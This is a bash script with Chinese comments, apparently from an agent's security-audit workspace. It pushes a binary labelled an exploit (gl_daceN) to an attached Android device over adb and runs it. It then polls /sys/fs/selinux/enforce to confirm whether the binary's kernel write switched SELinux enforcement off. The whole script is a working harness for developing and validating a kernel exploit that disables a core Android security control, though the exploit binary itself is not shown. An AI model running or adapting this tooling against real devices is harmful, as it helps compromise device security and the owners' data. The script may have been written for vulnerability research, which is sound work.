#!/bin/bash
# 探测 gl_daceN --w1-only 的 W1 写是否真的落到 selinux_enforcing：
# 设备本地高频轮询 /sys/fs/selinux/enforce，adb shell 把样本实时推到主机，
# 因此崩溃前最后若干帧已写入 poll_<tag>.log。
# 用法: bash poll_w1.sh <tag>     例如 bash poll_w1.sh 15
set -o pipefail

DEV=C101X36101815
HOSTDIR="E:/Users/Documents/Agent Workspace/security-audit/work/tools/ghostlock-app"
cd "$HOSTDIR" || exit 1
export MSYS_NO_PATHCONV=1

TAG="${1:-15}"
HOSTBIN="$HOSTDIR/gl_dace$TAG"
DEVBIN="/data/local/tmp/gl_dace$TAG"

if [ ! -f "$HOSTBIN" ]; then
  echo "no host binary: $HOSTBIN"; exit 1
fi

echo "== push $HOSTBIN -> $DEVBIN =="
adb -s "$DEV" push "$HOSTBIN" "$DEVBIN" && \
adb -s "$DEV" shell "chmod 755 $DEVBIN; ls -l $DEVBIN"
if [ $? -ne 0 ]; then echo "push/chmod failed"; exit 1; fi

POLL_LOG="poll_w1_gl$TAG.log"
RUN_LOG="run_w1_gl$TAG.log"

: > "$POLL_LOG"
echo "== device-side enforce poll start =="
adb -s "$DEV" shell "i=0; while :; do i=\$((i+1)); printf '%s: ' \$i; cat /sys/fs/selinux/enforce; done" \
  > "$POLL_LOG" 2>&1 &
POLL_PID=$!

sleep 3   # baseline samples of enforce==1

echo "== launching $DEVBIN --w1-only =="
adb -s "$DEV" shell "$DEVBIN --w1-only" > "$RUN_LOG" 2>&1
echo "exploit RC=$?"

sleep 8
kill $POLL_PID 2>/dev/null
wait $POLL_PID 2>/dev/null

echo "== poll samples: $(tr ' ' '\n' < "$POLL_LOG" | grep -c '^[0-9]*$') ticks, $(grep -o '1$' "$POLL_LOG" | wc -l) lines-of-1 (approx) =="
echo "== last 3 raw poll samples =="
tail -c 200 "$POLL_LOG"
echo
echo "== zero observed? =="
# each sample line looks like "<n>: 1"
if tr '\n' ' ' < "$POLL_LOG" | tr ':' '\n' | grep -qE "^ *0 *$"; then
  echo "*** W1 WRITE LANDED (enforce read 0) ***"
else
  echo "no 0 observed"
fi
echo "== run log tail =="
tail -12 "$RUN_LOG"
